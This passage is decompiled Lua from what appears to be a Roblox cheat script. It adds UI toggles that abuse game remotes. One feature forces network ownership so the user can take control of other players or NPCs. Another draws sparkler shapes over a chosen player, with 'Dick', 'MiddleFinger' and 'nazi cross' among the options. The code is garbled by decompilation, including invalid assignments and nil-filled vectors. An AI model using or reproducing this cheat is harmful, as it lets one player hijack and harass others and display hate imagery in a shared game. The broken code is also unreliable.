                    end
                });
                
                vm232 = FunTab;
                
                vm232.CreateSlider(vm232, {
                    ["Name"] = "Wings Speed     <font face=\"GothamBlack\" color=\"rgb(255,80,0)\">VELOCITY</font>",
                    ["Range"] = {
                        1,
                        10
                    },
                    ["Increment"] = .1,
                    ["CurrentValue"] = WingsSpeed,
                    ["Callback"] = function(arg1_267, ...)
                        WingsSpeed = arg1_267;
                        
                        return; 
                    end
                });
                
                vm232 = FunTab;
                
                vm232.CreateSlider(vm232, {
                    ["Name"] = "Wings Angle   <font face=\"GothamBlack\" color=\"rgb(0,200,255)\">TILT</font>",
                    ["Range"] = {
                        10,
                        60
                    },
                    ["Increment"] = 1,
                    ["CurrentValue"] = WingsAngle,
                    ["Callback"] = function(arg1_268, ...)
                        WingsAngle = arg1_268;
                        
                        return; 
                    end
                });
                
                CP = function(...)
                    
                    h = Instance.new("Part");
                    
                    h.Anchored = true;
                    h.CanCollide = false;
                    h.Transparency = 1;
                    h.Size = Vector3.new(1, 1, 1);
                    h.Parent = workspace;
                    
                    return h; 
                end;
                rebuildWings = function(...)
                    v1 = r357;
                    e = 143[3];
                    v1 = 143[1];
                    
                    for e, v2 in v1, ipairs(v1) do
                        u = e;
                        
                        if v2 then
                            v9 = v2.Handle;
                        end;
                        
                        if v2 then
                            d = v2.Handle;
                            
                            d.Destroy(d);
                        end;
                        
                        if v2 then
                            v9 = v2.Segments;
                        end;
                        
                        if v2 then
                            P = "Segments";
                            v4 = P[2];
                            j = P[3];
                            
                            for j, P in ipairs(v2[P]) do
                                R = j;
                                
                                if P then
                                    P.Destroy(P);
                                end; 
                            end;
                        end; 
                    end;
                    
                    r357 = {};
                    
                    for z = 1, 2 do
                        v4 = {};
                        R = PalletAmount / 2;
                        
                        for P = 1, R do
                            j = P;
                            
                            table.insert(v4, CP()); 
                        end;
                        
                        r357[v1] = {
                            ["Handle"] = CP(),
                            ["Segments"] = v4
                        }; 
                    end;
                    
                    return; 
                end;
                countAllWingPallets = function(...)
                    v1 = 95[2];
                    v2 = 95[1];
                    
                    for u, v4 in ipairs(getAllPalletFolders()) do
                        v9 = u;
                        X = v4.GetChildren;
                        P = X[3];
                        
                        for P, X in X[1], ipairs(X(v4)) do
                            H = P;
                            
                            if X then
                                d = ipairs;
                                N = X.Name == r356 or X.IsA(X, "Model");
                            end;
                            
                            if X then
                                0 = 0 + 1;
                            end; 
                        end; 
                    end;
                    
                    return 0; 
                end;
                cleanupALL = function(...)
                    v1 = 143[3];
                    
                    for v1, v9 in 143[1], ipairs(getAllPalletFolders()) do
                        v2 = v1;
                        
                        for j = #v9.GetChildren(v9), 1, -1 do
                            r367 = v9.GetChildren(v9)[j];
                            
                            if r367 and r367.Name == r356 then
                                pcall(function(...)
                                    d = DeleteToyRE;
                                    
                                    d.FireServer(d, r367);
                                    
                                    return; 
                                end);
                                
                                r358[r367] = nil;
                            end; 
                        end; 
                    end;
                    
                    return; 
                end;
                cleanupExcess = function(...)
                    h = 0;
                    v2 = {
                        ipairs(getAllPalletFolders())
                    };
                    u = v2[3];
                    v1 = v2[2];
                    
                    v2 = ipairs(getAllPalletFolders()); 
                end;
                CBM = function(arg1_269, ...)
                    h = arg1_269;
                    v1 = "WingGyro";
                    
                    e = h.FindFirstChild(h, v1);
                    g = e;
                    
                    if e then
                        
                        v1 = h.FindFirstChild(h, "WingPos");
                        g = v1;
                        
                        if v1 then
                            e.Name = "WingGyro";
                            v1.Name = "WingPos";
                            e.P = 15000;
                            e.D = 200;
                            e.MaxTorque = Vector3.new(1, 1, 1) * 10000000000;
                            v1.P = 15000;
                            v1.D = 200;
                            v1.MaxForce = Vector3.new(1, 1, 1) * 10000000000;
                            
                            g = arg1_269;
                            
                            e.Parent = g;
                            v1.Parent = h;
                            
                            return e, v1;
                        else
                            
                            g = Instance.new("BodyPosition");
                        end;
                    else
                        
                        g = Instance.new("BodyGyro");
                    end; 
                end;
                forceNetworkOwnership = function(arg1_270, ...)
                    r368 = arg1_270;
                    
                    if r358[r368] then
                        return;
                    end;
                    
                    r358[r368] = true;
                    
                    task.spawn(function(...)
                        h = r368;
                        e = "WaitForChild";
                        
                        e = h[e](h, "SoundPart", 3);
                        g = e;
                        
                        if e then
                        end; 
                    end);
                    
                    return; 
                end;
                setupAntiGrab = function(arg1_271, ...)
                    r369 = arg1_271;
                    
                    r370 = tick();
                    
                    task.spawn(function(...)
                        h = r369;
                        v1 = "SoundPart";
                        
                        e = h.WaitForChild(h, v1, 3);
                        g = e;
                        
                        if e then
                        end; 
                    end);
                    
                    return; 
                end;
                spawnPalletsSingle = function(arg1_272, ...)
                    if not canSpawn() or not r354 then
                        return;
                    end;
                    
                    if not getCurrentSpawnFolder() then
                        return;
                    end;
                    
                    u = workspace.CurrentCamera.CFrame.LookVector;
                    v2 = arg1_272.Position + u * -3;
                    d = SpawnToyRF;
                    
                    d.InvokeServer(d, r355, CFrame.new(v2, v2 + u), Vector3.new(0, 90, 0));
                    
                    return; 
                end;
                spawnPallets = function(arg1_273, ...)
                    r371 = arg1_273;
                    e = not canSpawn();
                    g = e;
                    
                    if e then
                    end; 
                end;
                
                task.spawn(function(...)
                    while true do
                        
                        u = r15("\xf6\xe0\xc7\xac", 31065853933698);
                        
                        task[r16[u]](2);
                        
                        if r354 then
                            v1 = u[3];
                            u = u[1];
                            
                            for v1, v9 in u, ipairs(getAllPalletFolders()) do
                                v2 = v1;
                                
                                watchFolder(v9); 
                            end;
                        end; 
                    end;
                    
                    return; 
                end);
                
                rebuildWings();
                
                vm249 = {
                    ipairs(getAllPalletFolders())
                };
                
                vm238, vm249 = ipairs(getAllPalletFolders())(vm249[2], vm249[3]);
                
                while vm238 do
                    
                    vm232 = vm250(vm254, vm249[3]);
                    
                    watchFolder(vm249); 
                end;
                
                vm232 = r25.RenderStepped;
                
                vm232.Connect(vm232, function(arg1_274, ...)
                    h = arg1_274;
                    
                    if not r354 then
                        return;
                    end;
                    
                    d = r26.Character;
                    e = h * (WingsSpeed + v1.Velocity.Magnitude / 40);
                    g = d;
                    v1 = g and d.FindFirstChild(d, "HumanoidRootPart");
                    
                    if not v1 then
                        return;
                    end;
                    
                    P = r15;
                    r359 = r359 + h * (WingsSpeed + v1.Velocity.Magnitude / 40);
                    r360 = r360 + h;
                    
                    if r360 >= 0.5 then
                        r360 = 0;
                        
                        spawnPallets(v1);
                    end;
                    
                    u = {};
                    R = P[3];
                    
                    for R, P in P[1], ipairs(getAllPalletFolders()) do
                        v2 = R;
                        t = P.GetChildren;
                        v12 = {
                            t(P)
                        };
                        N = t[2];
                        X = t[1];
                        
                        for v15, v12 in ipairs(k(v12)) do
                            H = v15;
                            
                            if v12 then
                                d = h * (WingsSpeed + v1.Velocity[j] / 40);
                                t = v12.Name == r356 or v12.IsA(v12, "Model");
                            end;
                            
                            d = h * (WingsSpeed + v1.Velocity[j] / 40);
                            
                            if v12 then
                                table.insert(u, v12);
                            end; 
                        end; 
                    end;
                    
                    H = r357;
                    
                    for P, H in ipairs(H) do
                        N = d;
                        v12 = d;
                        v14 = "WingsAngle";
                        v12 = d;
                        
                        if H then
                            v15 = H.Handle;
                        end;
                        
                        d = v12;
                        
                        if H then
                            H.Handle.CFrame = v1.CFrame * offsets[P] * CFrame.Angles(0, 0, math.sin(r359) * math.rad(Env[v14]) * (P == 1 and 1 or -1));
                        end;
                        
                        if H then
                            v15 = H.Segments;
                        end;
                        
                        d = d;
                        
                        if H then
                            v14 = "Segments";
                            f = H[v14];
                            b = v14[3];
                            
                            for b, f in v14[1], ipairs(f) do
                                v15 = b;
                                
                                if f then
                                    p = b == 1;
                                    
                                    if p then
                                        A = H.Handle.CFrame;
                                    end;
                                    
                                    d = v12;
                                    d = v12;
                                    A = f.CFrame;
                                    
                                    f.CFrame = A.Lerp(A, (p or H.Segments[b - 1].CFrame) * offsets[P], .45);
                                    
                                    A = u[(P - 1) * PalletAmount / 2 + b];
                                    
                                    if A then
                                        r = A.PrimaryPart or (A.FindFirstChild(A, "SoundPart") or A.FindFirstChildOfClass(A, "BasePart"));
                                        d = v12;
                                        
                                        if r then
                                            n = {
                                                CBM(r)
                                            };
                                            
                                            n[2].Position = f.Position;
                                            CBM(r).CFrame = f.CFrame * CFrame.Angles(0, math.rad(180), 0);
                                            r.CanCollide = false;
                                        end;
                                    end;
                                end; 
                            end;
                        end; 
                    end;
                    
                    return; 
                end);
                
                vm232 = FunTab;
                
                vm232.CreateLabel(vm232, "Control", "footprints");
                
                _G.ControlEnabled = false;
                _G.ControllingCreature = nil;
                
                lookAt = function(arg1_275, arg2_275, ...)
                    h = arg1_275;
                    v1 = (arg2_275 - h).Unit;
                    
                    u = v1.Cross(v1, Vector3.new(0, 1, 0));
                    
                    return CFrame.fromMatrix(h, u, u.Cross(u, v1)); 
                end;
                CheckOwnership = function(arg1_276, ...)
                    h = arg1_276;
                    
                    e = h.FindFirstChild(h, "PartOwner");
                    
                    if e then
                        g = e.Value == r26.Name;
                    end;
                    
                    return e; 
                end;
                SNOWshipOnce = function(arg1_277, ...)
                    h = arg1_277;
                    
                    if not h or not r26.Character then
                        return false;
                    end;
                    
                    if CheckOwnership(h) then
                        return true;
                    end;
                    
                    d = r26.Character;
                    
                    e = d.FindFirstChild(d, "HumanoidRootPart");
                    
                    if e then
                        g = (e.Position - h.Position).Magnitude <= 60;
                    end;
                    
                    if e then
                        d = SetNetworkOwner;
                        
                        d.FireServer(d, h, lookAt(e.Position, h.Position));
                        
                        return true;
                    end;
                    
                    return false; 
                end;
                handleDestroyGrabLine = function(arg1_278, ...)
                    h = arg1_278;
                    
                    d = h.FindFirstChild(h, "HumanoidRootPart");
                    
                    if d then
                        d = DestroyGrabLine;
                        
                        d.FireServer(d, d);
                    end;
                    
                    return; 
                end;
                getTarget = function(...)
                    h = r26.Character;
                    
                    if not h then
                        return nil;
                    end;
                    
                    e = Workspace.CurrentCamera;
                    
                    v1 = RaycastParams.new();
                    
                    v1.FilterDescendantsInstances = {
                        h
                    };
                    v1.FilterType = Enum.RaycastFilterType.Exclude;
                    
                    d = Workspace;
                    u = d.Raycast(d, e.CFrame.Position, e.CFrame.LookVector * 150, v1);
                    
                    if u then
                        d = u.Instance;
                        
                        v2 = d.FindFirstAncestorOfClass(d, "Model");
                        
                        if v2 then
                            g = v2.FindFirstChildOfClass(v2, "Humanoid") and v2 ~= h;
                            d = u.Instance;
                        end;
                        
                        if v2 then
                            if v2.Parent.Name == "CreatureBlobman" then
                                return nil;
                            end;
                            
                            return v2;
                        end;
                    end;
                    
                    return nil; 
                end;
                r372 = {};
                forceNoCollision = function(arg1_279, ...)
                    h = arg1_279;
                    d = pairs;
                    v2 = h.GetDescendants;
                    u = {
                        v2(h)
                    };
                    v1 = v2[3];
                    u = v2[1];
                    
                    for v1, v9 in u, d(k(u)) do
                        r373 = v9;
                        v2 = v1;
                        d = r373;
                        
                        if d.IsA(d, "BasePart") then
                            r373.CanCollide = false;
                            
                            R = r373;
                            
                            if not r372[R] then
                                j = r373;
                                
                                R = j.GetPropertyChangedSignal(j, "CanCollide");
                                r372[r373] = R.Connect(R, function(...)
                                    if _G.ControllingCreature and _G.ControlEnabled then
                                        r373.CanCollide = false;
                                    end;
                                    
                                    return; 
                                end);
                            end;
                        end; 
                    end;
                    
                    return; 
                end;
                clearCollisionConnections = function(...)
                    v1 = r372;
                    e = 143[3];
                    v1 = 143[1];
                    
                    for e, v2 in v1, pairs(v1) do
                        u = e;
                        
                        if v2 then
                            v2.Disconnect(v2);
                        end; 
                    end;
                    
                    r372 = {};
                    
                    return; 
                end;
                
                local function r374(arg1_280, ...)
                    r375 = arg1_280;
                    
                    if r375.Parent.Name == "CreatureBlobman" then
                        return;
                    end;
                    
                    if _G.ControllingCreature then
                        handleDestroyGrabLine(_G.ControllingCreature);
                        
                        _G.ControllingCreature = nil;
                        
                        task.wait(.1);
                    end;
                    
                    d = r375;
                    
                    r376 = d.FindFirstChildOfClass(d, "Humanoid");
                    v1 = r375;
                    u = v1.FindFirstChild(v1, "HumanoidRootPart");
                    g = u;
                    
                    if u then
                        r377 = u;
                        d = r375;
                        
                        r378 = d.FindFirstChild(d, "Head");
                        r379 = r26.Character;
                        d = r379;
                        r380 = d.FindFirstChildOfClass(d, "Humanoid");
                        d = r379;
                        r381 = d.FindFirstChild(d, "HumanoidRootPart");
                        
                        if not r377 or (not r376 or not r381) then
                            return;
                        end;
                        
                        _G.ControllingCreature = r375;
                        r380.AutoRotate = false;
                        
                        r382 = Instance.new("BodyVelocity", r377);
                        r382.MaxForce = Vector3.new(math.huge, 0, math.huge);
                        r382.Velocity = Vector3.new(0, 0, 0);
                        r383 = Instance.new("BodyGyro", r377);
                        r383.MaxTorque = Vector3.new(0, math.huge, 0);
                        r383.P = 40000;
                        r383.D = 500;
                        
                        d = r376;
                        
                        d.SetStateEnabled(d, Enum.HumanoidStateType.Seated, false);
                        
                        r376.Sit = false;
                        
                        forceNoCollision(r379);
                        
                        d = r379.DescendantAdded;
                        
                        r384 = d.Connect(d, function(arg1_281, ...)
                            r385 = arg1_281;
                            e = r385;
                            
                            v1 = e.IsA(e, "BasePart");
                            
                            if v1 then
                                g = _G.ControllingCreature;
                            end;
                            
                            if v1 then
                                r385.CanCollide = false;
                                
                                e = r385;
                                
                                v1 = e.GetPropertyChangedSignal(e, "CanCollide");
                                r372[r385] = v1.Connect(v1, function(...)
                                    u = r16;
                                    
                                    if _G.ControllingCreature and _G.ControlEnabled then
                                        r385.CanCollide = false;
                                    end;
                                    
                                    return; 
                                end);
                            end;
                            
                            return; 
                        end);
                        
                        task.spawn(function(...)
                            h = _G.ControllingCreature == r375;
                            g = r375.Parent and (_G.ControlEnabled and r379.Parent);
                            
                            while not h do
                                if h then
                                    h = Workspace.CurrentCamera;
                                    e = r380.MoveDirection;
                                    H = 5176254384490;
                                    
                                    r381.CFrame = r377[r16[r15("\xd1L\x10\xe8\xdab", H)]] * CFrame.new(0, -10, 0);
                                    
                                    r381.Velocity = Vector3.new(0, 0, 0);
                                    
                                    forceNoCollision(r379);
                                    
                                    d = SNOWshipOnce;
                                    v2 = r378;
                                    v1 = v2;
                                    
                                    if v2 then
                                        d = r16;
                                        
                                        d(v1);
                                        
                                        if e.Magnitude > 0 then
                                            d = r376;
                                            
                                            d.ChangeState(d, Enum.HumanoidStateType.Running);
                                            
                                            d = r376;
                                            
                                            d.Move(d, e, false);
                                            
                                            r382.Velocity = Vector3.new(e.X, 0, e.Z) * 26;
                                        else
                                            
                                            r382.Velocity = Vector3.new(0, 0, 0);
                                        end;
                                        
                                        r383.CFrame = CFrame.lookAt(r377.Position, r377.Position + Vector3.new(h.CFrame.LookVector.X, 0, h.CFrame.LookVector.Z));
                                        h.CameraSubject = r376;
                                        
                                        d = r25.Heartbeat;
                                        
                                        d.Wait(d);
                                    end;
                                    
                                    X = B[d].SeatPart.Parent ~= 0;
                                end;
                                
                                handleDestroyGrabLine(r375);
                                
                                d = r384;
                                
                                if d then
                                    d = r384;
                                    
                                    d.Disconnect(d);
                                end;
                                
                                clearCollisionConnections();
                                
                                d = r382;
                                
                                if d then
                                    d = r382;
                                    
                                    d.Destroy(d);
                                end;
                                
                                d = r383;
                                
                                if d then
                                    d = r383;
                                    
                                    d.Destroy(d);
                                end;
                                
                                r380.AutoRotate = true;
                                Workspace.CurrentCamera.CameraSubject = r380;
                                r381.Anchored = true;
                                
                                r381.AssemblyLinearVelocity = Vector3.new(0, 0, 0);
                                r381.CFrame = r377.CFrame * CFrame.new(10, 4, 0);
                                
                                task.wait(.2);
                                
                                r381.Anchored = false;
                                
                                v1 = r379;
                                v1 = "pairs";
                                
                                for e, v2 in pairs(v1.GetDescendants(v1)) do
                                    u = e;
                                    
                                    H = r15("\xfcF_\xbb`}\x13z", 9506979336523);
                                    
                                    if v2.IsA(v2, r16[H]) and (v2.Name ~= "CamPart" and v2.Name ~= "HumanoidRootPart") then
                                        v2.CanCollide = true;
                                    end; 
                                end;
                                
                                return; 
                            end;
                            
                            d = g[H];
                            g = r375.Parent and (_G.ControlEnabled and r379.Parent); 
                        end);
                        
                        return;
                    else
                        g = r375.PrimaryPart;
                    end; 
                end;
                
                vm254 = FunTab;
                
                vm254.CreateToggle(vm254, {
                    ["Name"] = "Control <b>X</b>  <font face=\"GothamBlack\" color=\"rgb(0,67,47)\">PLAYER</font>  &  <font face=\"GothamBlack\" color=\"rgb(255,34,0)\">NPC</font>\t <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
                    ["CurrentValue"] = false,
                    ["Flag"] = "PossessToggle",
                    ["Callback"] = function(arg1_282, ...)
                        h = arg1_282;
                        d = _G;
                        
                        d.ControlEnabled = h;
                        
                        if h then
                            d = r34;
                            
                            d.Notify(d, {
                                ["Title"] = "Info",
                                ["Content"] = "Look at target + Press 'X'",
                                ["Duration"] = 3
                            });
                        else
                            if _G.ControllingCreature then
                                handleDestroyGrabLine(_G.ControllingCreature);
                            end;
                            
                            _G.ControllingCreature = nil;
                            
                            clearCollisionConnections();
                            
                            return;
                        end; 
                    end
                });
                
                vm254 = FunTab;
                
                vm254.CreateParagraph(vm254, {
                    ["Title"] = "<font face=\"GothamBlack\" color=\"rgb(150,60,0)\">CONTROL SYSTEM</font>",
                    ["Content"] = "Press <b>X</b> and <b>AIM YOUR MOUSE</b> at a target. It can be a <b>SNOWMAN</b>, a <b>KID</b>, a <b>TURKEY</b>, or a <b>PLAYER</b>."
                });
                
                vm254 = r35.InputBegan;
                
                vm254.Connect(vm254, function(arg1_283, arg2_283, ...)
                    h = arg1_283;
                    e = arg2_283;
                    g = e;
                    
                    if e then
                        if e then
                            return;
                        end;
                        
                        if arg1_283.KeyCode == Enum.KeyCode.X then
                            if _G.ControllingCreature then
                                handleDestroyGrabLine(_G.ControllingCreature);
                                
                                _G.ControllingCreature = nil;
                                
                                clearCollisionConnections();
                            else
                                d = getTarget;
                                
                                v1 = d();
                                
                                if v1 then
                                    r374(v1);
                                else
                                    d = r34;
                                    
                                    d.Notify(d, {
                                        ["Title"] = "Error",
                                        ["Content"] = "No target found or blocked.",
                                        ["Duration"] = 2
                                    });
                                end;
                            end;
                        end;
                        
                        return;
                    else
                        g = not _G.ControlEnabled;
                    end; 
                end);
                
                vm254 = r35.JumpRequest;
                
                vm254.Connect(vm254, function(...)
                    d = _G.ControllingCreature;
                    
                    if d then
                        d = _G.ControllingCreature;
                        
                        h = d.FindFirstChildOfClass(d, "Humanoid");
                        
                        if h then
                            h.Jump = true;
                        end;
                    end;
                    
                    return; 
                end);
                
                vm254 = FunTab;
                
                vm254.CreateLabel(vm254, "Sparkles", "wand-sparkles");
                
                r386 = false;
                r387 = 3;
                r388 = false;
                r389 = "FireworkSparkler";
                r390 = "HeartSparkler";
                r391 = 4;
                r393 = "Heart";
                r394 = 1.5;
                r395 = {};
                r396 = {};
                r397 = false;
                r398 = 0;
                r399 = 0;
                r400 = {};
                r401 = false;
                r402 = {};
                vm254 = FunTab;
                PlayerDropdown = vm254.CreateDropdown(vm254, {
                    ["Name"] = "Target Player   <font face=\"GothamBlack\" color=\"rgb(0,255,255)\">SELECT</font>",
                    ["Options"] = {},
                    ["CurrentOption"] = {},
                    ["MultipleOptions"] = false,
                    ["Flag"] = "PlayerDropdown",
                    ["Callback"] = function(arg1_284, ...)
                        h = arg1_284;
                        
                        if not h or (not h[1] or h[1] == "None") then
                            return;
                        end;
                        
                        g = h[1];
                        
                        username = g.match(g, "@([%w_]+)");
                        
                        if username then
                            r392 = username;
                            
                            if r386 then
                                SE_rebuildHearts();
                            end;
                        end;
                        
                        return; 
                    end
                });
                vm254 = FunTab;
                
                vm254.CreateToggle(vm254, {
                    ["Name"] = "Enable Sparkle Shape   <font face=\"GothamBlack\" color=\"rgb(240,184,111)\">SPARKLER</font>   <font face=\"GothamBlack\" color=\"rgb(50,20,147)\">SHAPE</font>",
                    ["CurrentValue"] = false,
                    ["Flag"] = "SparkleHeartToggle",
                    ["Callback"] = function(arg1_285, ...)
                        h = arg1_285;
                        
                        if h then
                            g = not r392;
                        end;
                        
                        if h then
                            d = r34;
                            
                            d.Notify(d, {
                                ["Title"] = "Error",
                                ["Content"] = "Please select a target player first!",
                                ["Duration"] = 3,
                                ["Image"] = "x"
                            });
                        end;
                        
                        r386 = h;
                        
                        if h then
                            SE_rebuildHearts();
                            
                            v1 = v9[1];
                            u = v9[2];
                            
                            for v2, v4 in ipairs(getAllPalletFolders()) do
                                v9 = v2;
                                
                                SE_watchFolder(v4); 
                            end;
                        else
                            SE_cleanupALL();
                        end;
                        
                        return; 
                    end
                });
                
                vm254 = FunTab;
                
                vm254.CreateSlider(vm254, {
                    ["Name"] = "Sparkler Amount   <font face=\"GothamBlack\" color=\"rgb(255,215,0)\">1-5</font>",
                    ["Range"] = {
                        1,
                        5
                    },
                    ["Increment"] = 1,
                    ["CurrentValue"] = 5,
                    ["Flag"] = "SparklerAmount",
                    ["Callback"] = function(arg1_286, ...)
                        h = arg1_286;
                        old = r391;
                        r391 = h;
                        
                        if h < old then
                            SE_cleanupExcess();
                        end;
                        
                        SE_rebuildHearts();
                        
                        return; 
                    end
                });
                
                r391 = 5;
                vm288 = FunTab;
                
                vm288.CreateDropdown(vm288, {
                    ["Name"] = "Shape   <font face=\"GothamBlack\" color=\"rgb(130,50,0)\">PATTERN</font>",
                    ["Options"] = {
                        "Heart",
                        "Dick",
                        "L",
                        "MiddleFinger",
                        "nazi cross",
                        "Square",
                        "Triangle"
                    },
                    ["CurrentOption"] = {
                        "Heart"
                    },
                    ["Flag"] = "ShapeDropdown",
                    ["Callback"] = function(arg1_287, ...)
                        r393 = arg1_287[1];
                        r401 = false;
                        
                        generateShapePath();
                        
                        return; 
                    end
                });
                
                vm288 = FunTab;
                
                vm288.CreateToggle(vm288, {
                    ["Name"] = "Auto Regrab   <font face=\"GothamBlack\" color=\"rgb(240,140,0)\">PROTECT</font>",
                    ["CurrentValue"] = false,
                    ["Flag"] = "AutoRegrab",
                    ["Callback"] = function(arg1_288, ...)
                        r388 = arg1_288;
                        
                        return; 
                    end
                });
                
                vm288 = FunTab;
                
                vm288.CreateSlider(vm288, {
                    ["Name"] = "Size   <font face=\"GothamBlack\" color=\"rgb(0,255,127)\">Scale</font>\t <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
                    ["Range"] = {
                        0,
                        10
                    },
                    ["Increment"] = 1,
                    ["CurrentValue"] = 2,
                    ["Flag"] = "SizeScale",
                    ["Callback"] = function(arg1_289, ...)
                        r394 = arg1_289;
                        r401 = false;
                        
                        generateShapePath();
                        
                        return; 
                    end
                });
                
                vm288 = FunTab;
                
                vm288.CreateSlider(vm288, {
                    ["Name"] = "Height   <font face=\"GothamBlack\" color=\"rgb(255,0,30)\">OFFSET</font>",
                    ["Range"] = {
                        0,
                        100
                    },
                    ["Increment"] = 5,
                    ["CurrentValue"] = 20,
                    ["Flag"] = "HeightOffset",
                    ["Callback"] = function(arg1_290, ...)
                        SE_HeightOffset = arg1_290;
                        
                        return; 
                    end
                });
                
                SE_RotationOffset = 0;
                vm287 = FunTab;
                
                vm287.CreateSlider(vm287, {
                    ["Name"] = "Rotation <font face=\"GothamBlack\" color=\"rgb(0,255,0)\">TURN</font>",
                    ["Range"] = {
                        -360,
                        360
                    },
                    ["Increment"] = 5,
                    ["CurrentValue"] = 0,
                    ["Flag"] = "RotationOffset",
                    ["Callback"] = function(arg1_291, ...)
                        SE_RotationOffset = arg1_291;
                        
                        return; 
                    end
                });
                
                optionText = function(arg1_292, ...)
                    h = arg1_292;
                    
                    return string.format("\xf0\x9f\x91\xa4 @%s (%s)", h.Name, h.DisplayName or ""); 
                end;
                refreshDropdown = function(...)
                    h = {
                        optionText(r26)
                    };
                    u = r222;
                    e = u[2];
                    u = u[1];
                    
                    for v1, v9 in ipairs(u.GetPlayers(u)) do
                        v2 = v1;
                        
                        if v9 ~= r26 then
                            table.insert(h, optionText(v9));
                        end; 
                    end;
                    
                    d = PlayerDropdown;
                    
                    d.Refresh(d, h);
                    
                    return; 
                end;
                vm287 = r222.PlayerAdded;
                
                vm287.Connect(vm287, function(...)
                    task.wait(0.5);
                    
                    refreshDropdown();
                    
                    return; 
                end);
                
                vm287 = r222.PlayerRemoving;
                
                vm287.Connect(vm287, function(...)
                    task.wait(0.5);
                    
                    refreshDropdown();
                    
                    return; 
                end);
                
                refreshDropdown();
                
                generateShapePath = function(...)
                    if r401 then
                        return;
                    end;
                    
                    d = {};
                    r400 = d;
                    e = r394;
                    
                    if r393 == "Heart" then
                        for u = 0, h do
                            j = u / 3000 * math.pi * 2;
                            
                            R = math.sin(j);
                            r400[u] = Vector3.new(16 * R * R * R * e, (13 * math.cos(j) - 5 * math.cos(2 * j) - 2 * math.cos(3 * j) - math.cos(4 * j)) * e + 2, 0); 
                        end;
                    else
                        if r393 == "Dick" then
                            for u = 0, h do
                                j = u / 3000 * math.pi * 2;
                                
                                if j < math.pi then
                                    P = 4 * e * math.cos(j);
                                    R = 8 * e + 16 * e * math.sin(j);
                                else
                                    if j < math.pi * 1.5 then
                                        X = (j - math.pi) * 4;
                                        P = -5 * e + 4 * e * math.cos(X);
                                        R = -2 * e + 4 * e * math.sin(X);
                                    else
                                        X = (j - math.pi * 1.5) * 4 + math.pi;
                                        P = 5 * e + 4 * e * math.cos(X);
                                        R = -2 * e + 4 * e * math.sin(X);
                                    end;
                                    
                                    r400[u] = Vector3.new(nil, nil + 2, 0);
                                end; 
                            end;
                        else
                            if r393 == "L" then
                                v1 = 8 * e;
                                
                                for s = 0, h do
                                    
                                    b = math.abs(math.sin(v4 / 3000 * 2 * math.pi));
                                    
                                    if b < .6 then
                                        X = b / .6 * v1 * 2;
                                        f = 0;
                                    else
                                        X = v1 * 2;
                                        f = (b - .6) / .4 * 10 * e * 2;
                                    end;
                                    
                                    r400[v4] = Vector3.new(nil - v1, nil + 2, 0); 
                                end;
                            else
                                if r393 == "MiddleFinger" then
                                    v1 = 22 * e;
                                    u = 35 * e;
                                    v2 = 14 * e;
                                    
                                    for j = 0, h do
                                        X = j / 3000;
                                        
                                        if X < .05 then
                                            b = -v1 * 0.5;
                                            f = X / .05 * v2;
                                        else
                                            if X < .15 then
                                                c = (X - .05) / .1;
                                                n = (X - .05) / .1 * math.pi;
                                                b = -v1 * .4 + math.cos(math.pi - n) * v1 * .1;
                                                f = v2 + math.sin(n) * v2 * .2;
                                            else
                                                if X < 0.25 then
                                                    c = (X - .15) / .1;
                                                    n = (X - .15) / .1 * math.pi;
                                                    b = -v1 * .2 + math.cos(math.pi - n) * v1 * .1;
                                                    f = v2 + math.sin(n) * v2 * .2;
                                                else
                                                    c = X < .55;
                                                    
                                                    if c then
                                                        c = (X - 0.25) / .3;
                                                        
                                                        if c < .3 then
                                                            f = v2 + c / .3 * (u - v2);
                                                            b = -v1 * .1;
                                                        else
                                                            if c < .7 then
                                                                L = (c - .3) / .4;
                                                                G = (c - .3) / .4 * math.pi;
                                                                b = math.cos(math.pi - G) * v1 * .1;
                                                                f = u + math.sin(G) * v1 * .1;
                                                            else
                                                                b = v1 * .1;
                                                                f = u - (c - .7) / .3 * (u - v2);
                                                            end;
                                                        end;
                                                    else
                                                        if X < .65 then
                                                            c = (X - .55) / .1;
                                                            mK = (X - .55) / .1 * math.pi;
                                                            b = v1 * .2 + math.cos(math.pi - mK) * v1 * .1;
                                                            f = v2 + math.sin(mK) * v2 * .2;
                                                        else
                                                            if X < 0.75 then
                                                                c = (X - .65) / .1;
                                                                mK = (X - .65) / .1 * math.pi;
                                                                b = v1 * .4 + math.cos(math.pi - mK) * v1 * .1;
                                                                f = v2 + math.sin(mK) * v2 * .2;
                                                            else
                                                                if X < .8 then
                                                                    b = v1 * 0.5;
                                                                    f = v2 - (X - 0.75) / .05 * v2;
                                                                else
                                                                    b = v1 * 0.5 - (X - .8) / .2 * v1;
                                                                    f = 0;
                                                                end;
                                                                
                                                                r400[j] = Vector3.new(nil, nil, 0);
                                                            end;
                                                        end;
                                                    end;
                                                end;
                                            end;
                                        end; 
                                    end;
                                else
                                    if r393 == "Square" then
                                        v1 = 14 * e;
                                        
                                        for T = 0, h do
                                            R = v9 / 3000 * math.pi * 2;
                                            P = math.floor(R / (math.pi * 0.5)) % 4;
                                            X = R % (math.pi * 0.5) / (math.pi * 0.5) * 2 - 1;
                                            
                                            if P == 0 then
                                                b = X * v1;
                                                f = v1;
                                            else
                                                if P == 1 then
                                                    b = v1;
                                                    f = X * -v1;
                                                else
                                                    if math.floor(R / (math.pi * 0.5)) % 4 == 2 then
                                                        f = -v1;
                                                        b = X * -v1;
                                                    else
                                                        b = -v1;
                                                        f = X * v1;
                                                    end;
                                                    
                                                    r400[v9] = Vector3.new(nil, nil + 2, 0);
                                                end;
                                            end; 
                                        end;
                                    else
                                        if r393 == "nazi cross" then
                                            v1 = 12 * e;
                                            u = v1 * .4;
                                            v2 = {};
                                            
                                            for j = 0, h do
                                                X = j / 3000 * math.pi * 2;
                                                b = math.floor(X / (math.pi * 2 / 12)) % 12;
                                                f = X % (math.pi * 2 / 12) / (math.pi * 2 / 12);
                                                QK = 0;
                                                ZK = 0;
                                                
                                                if b == 0 then
                                                    QK = 0;
                                                    ZK = f * v1 * 0.5;
                                                else
                                                    if b == 1 then
                                                        ZK = v1 * 0.5;
                                                        QK = f * u;
                                                    else
                                                        if b == 2 then
                                                            ZK = v1 * 0.5 - f * v1 * 0.5;
                                                            QK = 0;
                                                        else
                                                            if b == 3 then
                                                                ZK = 0;
                                                                QK = -f * v1 * 0.5;
                                                            else
                                                                if b == 4 then
                                                                    ZK = f * u;
                                                                    QK = -v1 * 0.5;
                                                                else
                                                                    if b == 5 then
